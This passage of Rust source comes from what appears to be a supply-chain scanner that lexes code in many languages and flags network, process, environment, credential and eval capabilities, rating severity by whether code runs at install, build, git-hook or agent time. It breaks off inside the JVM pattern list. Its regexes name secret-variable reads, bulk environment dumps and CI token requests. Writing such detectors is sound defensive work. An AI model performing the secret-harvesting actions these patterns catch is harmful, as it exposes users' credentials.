//! Capability detection for source code (JS/TS, Python, Go, Rust, Ruby, PHP, JVM, C-family,
//! Lua, PowerShell, Perl).
//!
//! Like the shell analyzer, this does not build a syntax tree. A small lexer per language
//! family removes comments (so documentation does not alert) while keeping string
//! literals in place (so obfuscated payloads stay visible), and patterns then look for the
//! APIs that give code a capability: network, processes, the environment, credential
//! files, decoding and dynamic evaluation.
//!
//! What matters is *when* the code runs. The same `fetch()` is unremarkable in an app,
//! odd in a test, and alarming in an install hook, so severities come from [`When`].

use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::sync::LazyLock;

use regex::Regex;

use crate::analyzers::shell::{self, Downloads, EXFIL_HOSTS, ShellContext, host_matches};
use crate::finding::{Capability, Finding, Severity};

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Lang {
    Js,
    Py,
    Go,
    Rust,
    Ruby,
    Php,
    Jvm,
    C,
    Lua,
    PowerShell,
    Perl,
}

/// When a file's code runs, which decides how surprising a capability is.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum When {
    /// Application or library code: runs when someone calls it.
    Runtime,
    /// Test code: runs in CI, often with secrets in reach.
    Test,
    /// Build scripts and tool configs: run on every build.
    Build,
    /// Install/import-time hooks: run on `npm install`, `pip install`, interpreter start.
    Install,
    /// Editor tasks and dev containers: run when someone opens the repository.
    Ide,
    /// Git hooks and direnv: run on commit, checkout or `cd`.
    GitHook,
    /// AI-agent hooks and MCP servers: run by coding agents.
    Agent,
    /// CI scripts.
    Ci,
}

impl When {
    pub fn as_str(self) -> &'static str {
        match self {
            When::Runtime => "runtime",
            When::Test => "test",
            When::Build => "build",
            When::Install => "install",
            When::Ide => "ide",
            When::GitHook => "git-hook",
            When::Agent => "agent",
            When::Ci => "ci",
        }
    }

    /// Runs automatically, without anyone deliberately calling it.
    pub fn implicit(self) -> bool {
        !matches!(self, When::Runtime | When::Test)
    }
}

/// The language an interpreter reads, for the ones that are not shells.
pub fn lang_of_interpreter(name: &str) -> Option<Lang> {
    Some(match name {
        "node" | "nodejs" | "deno" | "bun" => Lang::Js,
        "ruby" => Lang::Ruby,
        "perl" => Lang::Perl,
        "php" => Lang::Php,
        "lua" => Lang::Lua,
        "pwsh" | "powershell" => Lang::PowerShell,
        _ if name.starts_with("python") => Lang::Py,
        _ => return None,
    })
}

pub fn lang_for(path: &str, text: &str) -> Option<Lang> {
    let lower = path.to_ascii_lowercase();
    let name = lower.rsplit('/').next().unwrap_or(&lower);
    let ext = name.rsplit_once('.').map(|(_, e)| e).unwrap_or("");
    let by_ext = match ext {
        "js" | "mjs" | "cjs" | "jsx" | "ts" | "mts" | "cts" | "tsx" | "vue" | "svelte" => {
            Some(Lang::Js)
        }
        "py" | "pyw" | "pyi" => Some(Lang::Py),
        "go" => Some(Lang::Go),
        "rs" => Some(Lang::Rust),
        "rb" | "rake" | "gemspec" | "ru" => Some(Lang::Ruby),
        "php" | "phtml" => Some(Lang::Php),
        "java" | "kt" | "kts" | "scala" | "groovy" | "gradle" => Some(Lang::Jvm),
        "c" | "h" | "cc" | "cpp" | "cxx" | "hpp" | "hh" | "m" | "mm" | "cs" | "swift" | "dart" => {
            Some(Lang::C)
        }
        "lua" => Some(Lang::Lua),
        "ps1" | "psm1" | "psd1" => Some(Lang::PowerShell),
        "pl" | "pm" => Some(Lang::Perl),
        _ => None,
    };
    if by_ext.is_some() {
        return by_ext;
    }
    if matches!(
        name,
        "rakefile" | "gemfile" | "vagrantfile" | "fastfile" | "podfile"
    ) {
        return Some(Lang::Ruby);
    }
    let first = text.lines().next().unwrap_or("");
    if first.starts_with("#!") {
        if first.contains("node") || first.contains("deno") || first.contains("bun") {
            return Some(Lang::Js);
        }
        if first.contains("python") {
            return Some(Lang::Py);
        }
        if first.contains("ruby") {
            return Some(Lang::Ruby);
        }
        if first.contains("perl") {
            return Some(Lang::Perl);
        }
        if first.contains("pwsh") || first.contains("powershell") {
            return Some(Lang::PowerShell);
        }
    }
    None
}

// ---------------------------------------------------------------------------------------
// Lexer
// ---------------------------------------------------------------------------------------

/// The file with comments blanked out. Line structure is preserved exactly.
pub struct Stripped {
    /// Code with comments replaced by spaces; string literals kept.
    pub code: Vec<String>,
    /// Code with comments *and* string contents blanked (for brace matching).
    pub skel: Vec<String>,
    /// String literal values (escapes decoded) with their 0-based starting line.
    pub strings: Vec<(usize, String)>,
}

struct Lexer<'a> {
    c: &'a [char],
    i: usize,
    code: Vec<char>,
    skel: Vec<char>,
    strings: Vec<(usize, String)>,
    line: usize,
    /// Last non-whitespace character emitted as code or string (not comments).
    last_sig: Option<char>,
}

impl<'a> Lexer<'a> {
    fn peek(&self, k: usize) -> Option<char> {
        self.c.get(self.i + k).copied()
    }

    fn at(&self, s: &str) -> bool {
        s.chars()
            .enumerate()
            .all(|(k, ch)| self.peek(k) == Some(ch))
    }

    /// Copy one char as code.
    fn keep(&mut self) {
        let ch = self.c[self.i];
        if ch == '\n' {
            self.line += 1;
        } else if !ch.is_whitespace() {
            self.last_sig = Some(ch);
        }
        self.code.push(ch);
        self.skel.push(ch);
        self.i += 1;
    }

    /// Copy one char as part of a string literal (kept in code, blanked in skel).
    fn keep_str(&mut self) {
        let ch = self.c[self.i];
        if ch == '\n' {
            self.line += 1;
            self.skel.push('\n');
        } else {
            self.skel.push(' ');
            if !ch.is_whitespace() {
                self.last_sig = Some(ch);
            }
        }
        self.code.push(ch);
        self.i += 1;
    }

    /// Blank one char (comment).
    fn blank(&mut self) {
        let ch = self.c[self.i];
        if ch == '\n' {
            self.line += 1;
            self.code.push('\n');
            self.skel.push('\n');
        } else {
            self.code.push(' ');
            self.skel.push(' ');
        }
        self.i += 1;
    }

    fn line_comment(&mut self) {
        while self.i < self.c.len() && self.c[self.i] != '\n' {
            self.blank();
        }
    }

    fn block_comment(&mut self, open: &str, close: &str, nests: bool) {
        for _ in 0..open.chars().count() {
            self.blank();
        }
        let mut depth = 1usize;
        while self.i < self.c.len() {
            if nests && self.at(open) {
                depth += 1;
                for _ in 0..open.chars().count() {
                    self.blank();
                }
                continue;
            }
            if self.at(close) {
                for _ in 0..close.chars().count() {
                    self.blank();
                }
                depth -= 1;
                if depth == 0 {
                    return;
                }
                continue;
            }
            self.blank();
        }
    }

    /// A quoted string. `close` ends it; backslash escapes when `escapes`; `multiline`
    /// strings may span lines (others end at the newline, to resynchronize).
    fn string(&mut self, open_len: usize, close: &str, escapes: bool, multiline: bool) {
        let start_line = self.line;
        for _ in 0..open_len {
            self.keep_str();
        }
        let mut raw = String::new();
        while self.i < self.c.len() {
            if self.at(close) {
                for _ in 0..close.chars().count() {
                    self.keep_str();
                }
                break;
            }
            let ch = self.c[self.i];
            if ch == '\n' && !multiline {
                break;
            }
            if escapes && ch == '\\' && self.i + 1 < self.c.len() {
                raw.push(ch);
                raw.push(self.c[self.i + 1]);
                self.keep_str();
                self.keep_str();
                continue;
            }
            raw.push(ch);
            self.keep_str();
        }
        let value = if escapes { unescape(&raw) } else { raw };
        self.strings.push((start_line, value));
    }

    /// JS template literal with `${…}` substitutions, which may nest strings and templates.
    fn template(&mut self) {
        let start_line = self.line;
        self.keep_str();
        let mut raw = String::new();
        while self.i < self.c.len() {
            let ch = self.c[self.i];
            if ch == '\\' && self.i + 1 < self.c.len() {
                raw.push(ch);
                raw.push(self.c[self.i + 1]);
                self.keep_str();
                self.keep_str();
                continue;
            }
            if ch == '`' {
                self.keep_str();
                break;
            }
            if ch == '$' && self.peek(1) == Some('{') {
                raw.push_str("${…}");
                self.keep();
                self.keep();
                self.js_expr_until_brace();
                continue;
            }
            raw.push(ch);
            self.keep_str();
        }
        self.strings.push((start_line, unescape(&raw)));
    }

    /// Code inside `${ … }` up to the matching close brace.
    fn js_expr_until_brace(&mut self) {
        let mut depth = 0usize;
        while self.i < self.c.len() {
            let ch = self.c[self.i];
            match ch {
                '{' => {
                    depth += 1;
                    self.keep();
                }
                '}' => {
                    self.keep();
                    if depth == 0 {
                        return;
                    }
                    depth -= 1;
                }
                '`' => self.template(),
                '\'' | '"' => {
                    let q = ch.to_string();
                    self.string(1, &q, true, false)
                }
                _ => self.keep(),
            }
        }
    }

    fn last_word(&self) -> String {
        let mut w: Vec<char> = self
            .code
            .iter()
            .rev()
            .skip_while(|c| c.is_whitespace())
            .take_while(|c| c.is_alphanumeric() || **c == '_' || **c == '$')
            .copied()
            .collect();
        w.reverse();
        w.into_iter().collect()
    }

    /// Is a `/` here the start of a JS regular-expression literal?
    fn js_regex_allowed(&self) -> bool {
        match self.last_sig {
            None => true,
            Some(c) if "(,=:[!&|?{};+-*%<>~^".contains(c) => true,
            Some(c) if c.is_alphanumeric() || c == '_' || c == '$' => matches!(
                self.last_word().as_str(),
                "return"
                    | "typeof"
                    | "case"
                    | "do"
                    | "else"
                    | "in"
                    | "of"
                    | "new"
                    | "delete"
                    | "void"
                    | "throw"
                    | "yield"
                    | "await"
            ),
            _ => false,
        }
    }

    fn js_regex(&mut self) -> bool {
        // Scan ahead on this line for the closing slash, outside character classes. Real
        // regex literals are short; the bound keeps hostile input from going quadratic.
        const MAX_REGEX_CHARS: usize = 512;
        let mut j = self.i + 1;
        let mut in_class = false;
        while j < self.c.len() && j - self.i <= MAX_REGEX_CHARS {
            match self.c[j] {
                '\n' => return false,
                '\\' => j += 1,
                '[' => in_class = true,
                ']' => in_class = false,
                '/' if !in_class => break,
                _ => {}
            }
            j += 1;
        }
        if j >= self.c.len() || j - self.i > MAX_REGEX_CHARS {
            return false;
        }
        while self.i <= j {
            self.keep_str();
        }
        // flags
        while self.i < self.c.len() && self.c[self.i].is_ascii_alphabetic() {
            self.keep();
        }
        true
    }
}

fn unescape(raw: &str) -> String {
    let mut out = String::new();
    let mut it = raw.chars().peekable();
    while let Some(c) = it.next() {
        if c != '\\' {
            out.push(c);
            continue;
        }
        match it.next() {
            Some('n') => out.push('\n'),
            Some('t') => out.push('\t'),
            Some('r') => out.push('\r'),
            Some('0') => out.push('\0'),
            Some('x') => {
                let h: String = it.by_ref().take(2).collect();
                match u32::from_str_radix(&h, 16).ok().and_then(char::from_u32) {
                    Some(ch) => out.push(ch),
                    None => {
                        out.push_str("\\x");
                        out.push_str(&h);
                    }
                }
            }
            Some('u') => {
                let h: String = if it.peek() == Some(&'{') {
                    it.next();
                    let s: String = it.by_ref().take_while(|c| *c != '}').collect();
                    s
                } else {
                    it.by_ref().take(4).collect()
                };
                match u32::from_str_radix(&h, 16).ok().and_then(char::from_u32) {
                    Some(ch) => out.push(ch),
                    None => {
                        out.push_str("\\u");
                        out.push_str(&h);
                    }
                }
            }
            Some(other) => out.push(other),
            None => out.push('\\'),
        }
    }
    out
}

pub fn strip(text: &str, lang: Lang) -> Stripped {
    let chars: Vec<char> = text.chars().collect();
    let mut lx = Lexer {
        c: &chars,
        i: 0,
        code: Vec::with_capacity(chars.len()),
        skel: Vec::with_capacity(chars.len()),
        strings: Vec::new(),
        line: 0,
        last_sig: None,
    };
    let c_like = matches!(
        lang,
        Lang::Js | Lang::Go | Lang::Rust | Lang::Php | Lang::Jvm | Lang::C
    );
    let hash_comments = matches!(
        lang,
        Lang::Py | Lang::Ruby | Lang::PowerShell | Lang::Perl | Lang::Php
    );
    while lx.i < chars.len() {
        let ch = chars[lx.i];
        let at_line_start = lx.i == 0 || chars[lx.i - 1] == '\n';
        // Comments.
        if c_like && lx.at("//") {
            lx.line_comment();
            continue;
        }
        if c_like && lx.at("/*") {
            lx.block_comment("/*", "*/", lang == Lang::Rust);
            continue;
        }
        if hash_comments && ch == '#' {
            if lang == Lang::Php && lx.peek(1) == Some('[') {
                lx.keep();
                continue;
            }
            if lang == Lang::Perl && lx.i > 0 && chars[lx.i - 1] == '$' {
                lx.keep();
                continue;
            }
            if lang == Lang::PowerShell && lx.i > 0 && chars[lx.i - 1] == '<' {
                lx.keep();
                continue;
            }
            lx.line_comment();
            continue;
        }
        if lang == Lang::PowerShell && lx.at("<#") {
            lx.block_comment("<#", "#>", false);
            continue;
        }
        if lang == Lang::Ruby && at_line_start && lx.at("=begin") {
            lx.block_comment("=begin", "=end", false);
            continue;
        }
        if lang == Lang::Lua && lx.at("--") {
            if lx.at("--[[") {
                lx.block_comment("--[[", "]]", false);
            } else {
                lx.line_comment();
            }
            continue;
        }
        // Strings.
        match lang {
            Lang::Py => {
                // Prefixes (r, b, f, u and combinations) are ordinary identifier chars here.
                if lx.at("\"\"\"") {
                    lx.string(3, "\"\"\"", true, true);
                    continue;
                }
                if lx.at("'''") {
                    lx.string(3, "'''", true, true);
                    continue;
                }
                if ch == '"' || ch == '\'' {
                    lx.string(1, &ch.to_string(), true, false);
                    continue;
                }
            }
            Lang::Js => {
                if ch == '`' {
                    lx.template();
                    continue;
                }
                if ch == '"' || ch == '\'' {
                    lx.string(1, &ch.to_string(), true, false);
                    continue;
                }
                if ch == '/' && lx.js_regex_allowed() && lx.js_regex() {
                    continue;
                }
            }
            Lang::Go => {
                if ch == '`' {
                    lx.string(1, "`", false, true);
                    continue;
                }
                if ch == '"' {
                    lx.string(1, "\"", true, false);
                    continue;
                }
                if ch == '\'' {
                    lx.string(1, "'", true, false);
                    continue;
                }
            }
            Lang::Rust => {
                // Raw strings r"…", r#"…"#, br#"…"#.
                let prev_ident =
                    lx.i > 0 && (chars[lx.i - 1].is_alphanumeric() || chars[lx.i - 1] == '_');
                if !prev_ident && (ch == 'r' || (ch == 'b' && lx.peek(1) == Some('r'))) {
                    let off = if ch == 'b' { 2 } else { 1 };
                    let mut hashes = 0;
                    while lx.peek(off + hashes) == Some('#') {
                        hashes += 1;
                    }
                    if lx.peek(off + hashes) == Some('"') {
                        let close = format!("\"{}", "#".repeat(hashes));
                        lx.string(off + hashes + 1, &close, false, true);
                        continue;
                    }
                }
                if ch == '"' {
                    lx.string(1, "\"", true, true);
                    continue;
                }
                if ch == '\'' {
                    // Char literal ('a', '\n', '\u{1F600}') or lifetime/label ('a).
                    let is_char = lx.peek(1) == Some('\\') || lx.peek(2) == Some('\'');
                    if is_char {
                        lx.string(1, "'", true, false);
                        continue;
                    }
                }
            }
            Lang::Ruby | Lang::Perl => {
                if ch == '"' || ch == '\'' || ch == '`' {
                    lx.string(1, &ch.to_string(), true, true);
                    continue;
                }
            }
            Lang::Php => {
                if ch == '"' || ch == '\'' || ch == '`' {
                    lx.string(1, &ch.to_string(), true, true);
                    continue;
                }
            }
            Lang::Jvm => {
                if lx.at("\"\"\"") {
                    lx.string(3, "\"\"\"", true, true);
                    continue;
                }
                if ch == '"' || ch == '\'' {
                    lx.string(1, &ch.to_string(), true, false);
                    continue;
                }
            }
            Lang::C => {
                if ch == '"' || ch == '\'' {
                    lx.string(1, &ch.to_string(), true, false);
                    continue;
                }
            }
            Lang::Lua => {
                if lx.at("[[") {
                    lx.string(2, "]]", false, true);
                    continue;
                }
                if ch == '"' || ch == '\'' {
                    lx.string(1, &ch.to_string(), true, false);
                    continue;
                }
            }
            Lang::PowerShell => {
                if ch == '"' || ch == '\'' {
                    // PowerShell escapes with a backtick; treat strings as opaque.
                    lx.string(1, &ch.to_string(), false, true);
                    continue;
                }
            }
        }
        lx.keep();
    }
    let to_lines = |v: &[char]| -> Vec<String> {
        v.iter()
            .collect::<String>()
            .split('\n')
            .map(str::to_string)
            .collect()
    };
    Stripped {
        code: to_lines(&lx.code),
        skel: to_lines(&lx.skel),
        strings: lx.strings,
    }
}

// ---------------------------------------------------------------------------------------
// Patterns
// ---------------------------------------------------------------------------------------

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, PartialOrd, Ord)]
enum Kind {
    Egress,
    Upload,
    Exec,
    EnvBulk,
    SecretEnv,
    Cred,
    Imds,
    Oidc,
    Decode,
    Eval,
    DynLoad,
}

impl Kind {
    fn capability(self) -> Capability {
        match self {
            Kind::Egress => Capability::NetEgress,
            Kind::Upload => Capability::NetUpload,
            Kind::Exec => Capability::ProcExec,
            Kind::EnvBulk => Capability::EnvReadBulk,
            Kind::SecretEnv => Capability::SecretCtx,
            Kind::Cred | Kind::Imds => Capability::CredFileRead,
            Kind::Oidc => Capability::OidcMint,
            Kind::Decode => Capability::DecodeExec,
            Kind::Eval | Kind::DynLoad => Capability::DynEval,
        }
    }

    fn rule(self) -> &'static str {
        match self {
            Kind::Egress | Kind::Upload => "C1",
            Kind::Exec => "C2",
            Kind::EnvBulk | Kind::SecretEnv => "C3",
            Kind::Cred | Kind::Imds => "C4",
            Kind::Oidc => "C6",
            Kind::Decode => "C5",
            Kind::Eval | Kind::DynLoad => "O6",
        }
    }

    fn title(self) -> &'static str {
        match self {
            Kind::Egress => "Makes network requests",
            Kind::Upload => "Sends data over the network",
            Kind::Exec => "Runs other programs",
            Kind::EnvBulk => "Reads the whole environment",
            Kind::SecretEnv => "Reads a secret-looking environment variable",
            Kind::Cred => "Reads credential or wallet files",
            Kind::Imds => "Queries the cloud metadata endpoint (instance credentials)",
            Kind::Oidc => "Requests a CI identity token",
            Kind::Decode => "Decodes data",
            Kind::Eval => "Evaluates code built at run time",
            Kind::DynLoad => "Loads code from a computed name",
        }
    }
}

struct Pat {
    re: Regex,
    kind: Kind,
    /// Fixed API name; when empty, capture group 1 (or the whole match) names the API.
    api: &'static str,
}

fn pats(list: &[(&str, Kind, &'static str)]) -> Vec<Pat> {
    list.iter()
        .map(|(re, kind, api)| Pat {
            re: Regex::new(re).unwrap_or_else(|e| panic!("bad pattern {re}: {e}")),
            kind: *kind,
            api,
        })
        .collect()
}

const SECRET_NAME: &str = r"[A-Z0-9_]*(?:TOKEN|SECRET|PASSW(?:OR)?D|API_?KEY|PRIVATE_?KEY|ACCESS_?KEY|CREDENTIALS?|AUTH_KEY|SESSION_KEY)[A-Z0-9_]*";

static JS: LazyLock<Vec<Pat>> = LazyLock::new(|| {
    use Kind::*;
    let secret = format!(r#"process\.env(?:\.|\[\s*['"`])({SECRET_NAME})\b"#);
    let mut v = pats(&[
        (r"\bfetch\s*\(", Egress, "fetch"),
        (r"\bXMLHttpRequest\b", Egress, "XMLHttpRequest"),
        (r"\bnew\s+WebSocket\s*\(", Egress, "WebSocket"),
        (r"\bnavigator\.sendBeacon\s*\(", Upload, "sendBeacon"),
        (
            r"\b(https?|http2|net|tls|dgram)\.(?:request|get|connect|createConnection|Socket|createSocket)\s*\(",
            Egress,
            "",
        ),
        (
            r#"(?:require\s*\(\s*|from\s+|import\s+)['"`](?:node:)?(https?|http2|net|tls|dgram|dns|undici|axios|node-fetch|got|superagent|request|ws|socket\.io-client|ky)['"`]"#,
            Egress,
            "",
        ),
        (
            r"\baxios\s*\.\s*(?:post|put|patch)\s*\(",
            Upload,
            "axios.post",
        ),
        (
            r#"method\s*:\s*['"`](?:POST|PUT|PATCH)['"`]"#,
            Upload,
            "POST",
        ),
        (r"\bdns\.(?:resolve\w*|lookup)\s*\(", Egress, "dns"),
        (
            r#"(?:require\s*\(\s*|from\s+|import\s+)['"`](?:node:)?(child_process|execa|shelljs|cross-spawn|zx)['"`]"#,
            Exec,
            "",
        ),
        (
            r"\b(?:child_process|childProcess|cp)\.(?:exec\w*|spawn\w*|fork)\s*\(",
            Exec,
            "child_process",
        ),
        (
            r"(?:^|[^.\w$])(?:execSync|execFileSync|spawnSync)\s*\(",
            Exec,
            "child_process",
        ),
        (
            r"\b(?:Bun\.spawn(?:Sync)?|Deno\.(?:Command|run))\s*\(",
            Exec,
            "bun/deno spawn",
        ),
        (
            r#"process\.binding\s*\(\s*['"]spawn_sync"#,
            Exec,
            "process.binding",
        ),
        (
            r"\bJSON\.stringify\s*\(\s*process\.env\s*[,)]",
            EnvBulk,
            "process.env",
        ),
        (
            r"\bObject\.(?:keys|entries|values|assign|fromEntries)\s*\(\s*(?:\{\s*\}\s*,\s*)?process\.env\s*[,)]",
            EnvBulk,
            "process.env",
        ),
        (
            r"\bfor\s*\(\s*(?:const|let|var)?\s*\w+\s+in\s+process\.env\b",
            EnvBulk,
            "process.env",
        ),
        (
            r"\b(?:Deno\.env\.toObject\s*\(|Bun\.env\s*[,)])",
            EnvBulk,
            "process.env",
        ),
        (r"\bprocess\.env\s*\)", EnvBulk, "process.env"),
        (
            r"ACTIONS_ID_TOKEN_REQUEST_(?:URL|TOKEN)|\bgetIDToken\s*\(",
            Oidc,
            "OIDC token",
        ),
        (
            r#"Buffer\.from\s*\([^)]*,\s*['"`](?:base64|hex|base64url)['"`]"#,
            Decode,
            "Buffer.from(base64)",
        ),
        (r"\batob\s*\(", Decode, "atob"),
        (
            r"\bString\.fromCharCode\s*\(\s*(?:\.\.\.|\d+\s*,\s*\d+\s*,)",
            Decode,
            "String.fromCharCode",
        ),
        (
            r"\bzlib\.(?:inflate|gunzip|brotliDecompress|unzip)\w*\s*\(",
            Decode,
            "zlib",
        ),
        (r"(?:^|[^.\w$])eval\s*\(", Eval, "eval"),
        (r"\bnew\s+Function\s*\(", Eval, "new Function"),
        (r#"(?:^|[^.\w$])Function\s*\(\s*['"`]"#, Eval, "Function()"),
        (
            r"\bvm\.(?:runIn\w*Context|runInThisContext|Script|compileFunction|SourceTextModule)\b",
            Eval,
            "vm",
        ),
        (
            r#"\bset(?:Timeout|Interval)\s*\(\s*['"`]"#,
            Eval,
            "setTimeout(string)",
        ),
        (
            r#"\brequire\s*\(\s*[^'"`\s)]"#,
            DynLoad,
            "require(expression)",
        ),
    ]);
    v.push(Pat {
        re: Regex::new(&secret).expect("regex"),
        kind: SecretEnv,
        api: "",
    });
    v
});

static PY: LazyLock<Vec<Pat>> = LazyLock::new(|| {
    use Kind::*;
    let secret = format!(
        r#"\bos\.(?:environ\s*\[\s*|environ\.get\s*\(\s*|getenv\s*\(\s*)['"]({SECRET_NAME})['"]"#
    );
    let mut v = pats(&[
        (
            r"^\s*(?:import|from)\s+(requests|urllib3|urllib\.request|urllib2|http\.client|httplib|httpx|aiohttp|socket|ftplib|smtplib|telnetlib|paramiko|websockets?|pycurl|dns\.resolver)\b",
            Egress,
            "",
        ),
        (
            r"\b(?:requests|httpx|session)\.(?:post|put|patch)\s*\(",
            Upload,
            "requests.post",
        ),
        (
            r"\b(?:requests|httpx)\.(?:get|head|request|Session|Client|AsyncClient)\b",
            Egress,
            "requests",
        ),
        (
            r"\burlopen\s*\(|\burllib\.request\.Request\s*\(",
            Egress,
            "urllib",
        ),
        (
            r"\bsocket\.(?:socket|create_connection)\s*\(",
            Egress,
            "socket",
        ),
        (
            r"^\s*(?:import|from)\s+(subprocess|pty|commands)\b",
            Exec,
            "",
        ),
        (
            r"\bsubprocess\.(?:run|call|check_call|check_output|Popen|getoutput|getstatusoutput)\s*\(",
            Exec,
            "subprocess",
        ),
        (
            r"\bos\.(?:system|popen|exec[lv]p?e?|spawn[lv]p?e?|posix_spawnp?)\s*\(",
            Exec,
            "os.system",
        ),
        (r"\bpty\.spawn\s*\(", Exec, "pty.spawn"),
        (
            r"\b(?:dict|str|repr|json\.dumps|print|base64\.b64encode|pickle\.dumps)\s*\(\s*(?:dict\s*\(\s*)?os\.environ\s*\)?\s*[,)]",
            EnvBulk,
            "os.environ",
        ),
        (
            r"\bos\.environ\.(?:items|keys|values)\s*\(",
            EnvBulk,
            "os.environ",
        ),
        (
            r"\bfor\s+\w+(?:\s*,\s*\w+)?\s+in\s+os\.environ\b",
            EnvBulk,
            "os.environ",
        ),
        (
            r"ACTIONS_ID_TOKEN_REQUEST_(?:URL|TOKEN)",
            Oidc,
            "OIDC token",
        ),
        (
            r"\b(base64\.(?:b64decode|b32decode|b16decode|a85decode|b85decode|decodebytes|urlsafe_b64decode)|binascii\.(?:unhexlify|a2b_base64|a2b_hex)|bytes\.fromhex|zlib\.decompress|lzma\.decompress|bz2\.decompress|gzip\.decompress|marshal\.loads)\s*\(",
            Decode,
            "",
        ),
        (
            r#"\bcodecs\.decode\s*\([^)]*['"](?:rot13|rot_13|hex|base64|zlib)['"]"#,
            Decode,
            "codecs.decode",
        ),
        (r"(?:^|[^.\w])(exec|eval)\s*\(", Eval, ""),
        (r"(?:^|[^.\w])compile\s*\(", Eval, "compile"),
        (r"(?:^|[^.\w])__import__\s*\(", DynLoad, "__import__"),
        (r"\bimportlib\.import_module\s*\(", DynLoad, "importlib"),
    ]);
    v.push(Pat {
        re: Regex::new(&secret).expect("regex"),
        kind: SecretEnv,
        api: "",
    });
    v
});

static GO: LazyLock<Vec<Pat>> = LazyLock::new(|| {
    use Kind::*;
    let secret = format!(r#"\bos\.(?:Getenv|LookupEnv)\s*\(\s*"({SECRET_NAME})""#);
    let mut v = pats(&[
        (
            r#"^\s*(?:import\s+)?(?:[\w.]+\s+)?"(net/http|net|net/smtp|net/rpc|golang\.org/x/net/[\w/]+|github\.com/go-resty/resty[\w/]*)""#,
            Egress,
            "",
        ),
        (
            r"\bhttp\.(?:Get|Head|NewRequest(?:WithContext)?)\s*\(",
            Egress,
            "net/http",
        ),
        (r"\bhttp\.(?:Post|PostForm)\s*\(", Upload, "http.Post"),
        (r"\bnet\.Dial(?:Timeout|TCP|UDP)?\s*\(", Egress, "net.Dial"),
        (r#"^\s*(?:import\s+)?(?:[\w.]+\s+)?"(os/exec)""#, Exec, ""),
        (r"\bexec\.Command(?:Context)?\s*\(", Exec, "os/exec"),
        (
            r"\b(?:syscall\.(?:Exec|ForkExec|StartProcess)|os\.StartProcess)\s*\(",
            Exec,
            "syscall.Exec",
        ),
        (r"\bos\.Environ\s*\(\s*\)", EnvBulk, "os.Environ"),
        (
            r"ACTIONS_ID_TOKEN_REQUEST_(?:URL|TOKEN)",
            Oidc,
            "OIDC token",
        ),
        (
            r"\b(?:base64\.(?:Std|URL|RawStd|RawURL)Encoding\.DecodeString|hex\.DecodeString|gzip\.NewReader)\s*\(",
            Decode,
            "decode",
        ),
        (r"\bplugin\.Open\s*\(", DynLoad, "plugin.Open"),
    ]);
    v.push(Pat {
        re: Regex::new(&secret).expect("regex"),
        kind: SecretEnv,
        api: "",
    });
    v
});

static RUST: LazyLock<Vec<Pat>> = LazyLock::new(|| {
    use Kind::*;
    let secret = format!(r#"\benv::var(?:_os)?\s*\(\s*"({SECRET_NAME})""#);
    let mut v = pats(&[
        (
            r"\b(reqwest|ureq|hyper|attohttpc|isahc|surf|curl)::",
            Egress,
            "",
        ),
        (
            r"^\s*use\s+(reqwest|ureq|hyper|attohttpc|isahc|surf|curl)\b",
            Egress,
            "",
        ),
        (
            r"\b(?:TcpStream|UdpSocket)::(?:connect|bind)\s*\(",
            Egress,
            "std::net",
        ),
        (r"\bCommand::new\s*\(", Exec, "std::process::Command"),
        (r"\benv::vars(?:_os)?\s*\(\s*\)", EnvBulk, "env::vars"),
        (
            r"ACTIONS_ID_TOKEN_REQUEST_(?:URL|TOKEN)",
            Oidc,
            "OIDC token",
        ),
        (
            r"\b(?:base64::|hex::decode\s*\(|BASE64_\w+\.decode\s*\(|STANDARD\.decode\s*\(|flate2::)",
            Decode,
            "decode",
        ),
        (r"\b(?:libloading::|dlopen\s*\()", DynLoad, "dlopen"),
    ]);
    v.push(Pat {
        re: Regex::new(&secret).expect("regex"),
        kind: SecretEnv,
        api: "",
    });
    v
});

static RUBY: LazyLock<Vec<Pat>> = LazyLock::new(|| {
    use Kind::*;
    let secret = format!(r#"\bENV(?:\[\s*|\.fetch\s*\(\s*)['"]({SECRET_NAME})['"]"#);
    let mut v = pats(&[
        (
            r#"\brequire\s*\(?\s*['"](net/https?|open-uri|socket|httparty|faraday|rest-client|excon|typhoeus)['"]"#,
            Egress,
            "",
        ),
        (
            r"\b(?:Net::HTTP|URI\.open|TCPSocket\.(?:new|open))\b",
            Egress,
            "net/http",
        ),
        (r"\bNet::HTTP\.post(?:_form)?\b", Upload, "Net::HTTP.post"),
        (r"`[^`\n]+`|%x[\{\(\[]", Exec, "backticks"),
        (
            r#"(?:^|[^.\w])(?:system|exec|spawn)\s*[\( ]\s*['"]"#,
            Exec,
            "system",
        ),
        (
            r"\b(?:IO\.popen|Open3\.\w+|Process\.spawn)\b",
            Exec,
            "popen",
        ),
        (
            r"\bENV\.(?:to_h|to_hash|to_a|each\w*|map|select|keys|values|inspect|to_s)\b",
            EnvBulk,
            "ENV",
        ),
        (
            r"\b(?:Base64\.(?:decode64|strict_decode64|urlsafe_decode64)|Zlib::Inflate)\b",
            Decode,
            "Base64.decode64",
        ),
        (r#"\.unpack1?\s*\(\s*['"]m"#, Decode, "unpack(m)"),
        (r"(?:^|[^.\w])(?:eval|instance_eval)\s*[\( ]", Eval, "eval"),
    ]);
    v.push(Pat {
        re: Regex::new(&secret).expect("regex"),
        kind: SecretEnv,
        api: "",
    });
    v
});

static PHP: LazyLock<Vec<Pat>> = LazyLock::new(|| {
    use Kind::*;
    pats(&[
        (
            r"\b(?:curl_exec|curl_init|fsockopen|stream_socket_client)\s*\(",
            Egress,
            "curl",
        ),
        (
            r#"\bfile_get_contents\s*\(\s*['"]https?://"#,
            Egress,
            "file_get_contents(url)",
        ),
        (
            r"(?:^|[^.\w>$])(?:shell_exec|exec|system|passthru|proc_open|popen|pcntl_exec)\s*\(",
            Exec,
            "exec",
        ),
        (
            r"\bgetenv\s*\(\s*\)|\b(?:print_r|json_encode|var_export|serialize)\s*\(\s*\$_ENV\b",
            EnvBulk,
            "getenv()",
        ),
        (
            r"\b(?:base64_decode|gzinflate|gzuncompress|gzdecode|str_rot13|hex2bin|convert_uudecode)\s*\(",
            Decode,
            "base64_decode",
        ),
        (
            r"(?:^|[^.\w>$:])(?:eval|create_function)\s*\(",
            Eval,
            "eval",
        ),
    ])
});

static JVM: LazyLock<Vec<Pat>> = LazyLock::new(|| {
    use Kind::*;
    let secret = format!(r#"\bSystem\.getenv\s*\(\s*"({SECRET_NAME})""#);
    let mut v = pats(&[
        (
